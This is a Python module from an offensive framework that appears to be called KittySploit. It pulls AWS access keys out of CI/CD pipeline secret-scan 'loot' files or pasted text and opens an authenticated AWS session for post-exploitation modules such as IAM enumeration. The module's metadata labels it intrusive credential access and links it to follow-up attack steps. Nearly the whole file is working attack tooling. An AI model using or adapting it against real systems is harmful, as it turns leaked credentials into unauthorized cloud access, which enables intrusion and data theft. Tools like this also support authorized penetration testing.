#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Spawn a local AWS session from AKIA keys leaked in CI/CD loot."""

from __future__ import annotations

import json
from pathlib import Path

from kittysploit import *
from core.framework.base_module import ModuleResult
from lib.protocols.cicd.loot_token_bridge import LootTokenBridge


class Module(Post):
    __info__ = {
        "name": "Spawn AWS session from CI/CD loot",
        "description": (
            "Extract AWS access keys from pipeline secret scan JSON/YAML and open "
            "listeners/aws/bind_api_credentials for post/aws modules."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.AWS,
        "tags": ["cicd", "aws", "loot", "cloud"],
        "agent": {
            "risk": "intrusive",
            "effects": ["credential_access"],
            "approval_required": True,
            "produces": ["cloud_credentials"],
            "chain": {
                "consumes_capabilities": ["cloud_credentials"],
                "suggested_followups": ["post/aws/gather/enum_iam"],
            },
        },
    }

    session_id = OptString("", "Optional CICD session (unused)", False, advanced=True)
    cicd_session_id = OptString("", "CICD session to re-use scan export context", False)
    loot_path = OptString("", "scan_pipeline_secrets export JSON path", False)
    inline_text = OptString("", "YAML/text containing AKIA keys", False)
    aws_access_key_id = OptString("", "Override AKIA key", False)
    aws_secret_access_key = OptString("", "Override secret key", False)
    aws_region = OptString("us-east-1", "AWS region", False)

    def __init__(self, framework=None):
        super().__init__(framework)
        self.aws_session_id = ""

    def check(self):
        return True

    def run(self):
        self.aws_session_id = ""
        bridge = LootTokenBridge()
        access_key = str(self.aws_access_key_id or "").strip()
        secret = str(self.aws_secret_access_key or "")

        if not access_key:
            text_parts: list[str] = []
            inline = str(self.inline_text or "").strip()
            if inline:
                text_parts.append(inline)
            loot = str(self.loot_path or "").strip()
            if loot:
                path = Path(self.output_dir_path(loot)) if hasattr(self, "output_dir_path") else Path(loot)
                if not path.is_file() and self.framework:
                    path = Path(getattr(self.framework, "output_dir", ".")) / loot.lstrip("/")
                payload = bridge.read_loot_file(path)
                if isinstance(payload, str):
                    text_parts.append(payload)
                elif payload is not None:
                    text_parts.append(json.dumps(payload))
            blob = "\n".join(text_parts)
            pairs = bridge.extract_aws_keys(blob)
            if pairs:
                access_key = pairs[0].get("access_key_id") or ""
                secret = secret or pairs[0].get("secret_access_key") or ""

        if not access_key or not secret:
            print_error("AWS access key and secret are required (set explicitly or via loot)")
            return False

        print_status(f"Opening local AWS session for {access_key[:8]}…")
        session_id = bridge.spawn_aws_session(
            self.framework,
            access_key_id=access_key,
            secret_access_key=secret,
            region=str(self.aws_region or "us-east-1"),
        )
        if not session_id:
            print_error("AWS BIND session failed")
            return False

        self.aws_session_id = session_id
        print_success(f"AWS session: {session_id}")
        print_info("Try: post/aws/gather/enum_iam")
        return ModuleResult(success=True, session_id=session_id)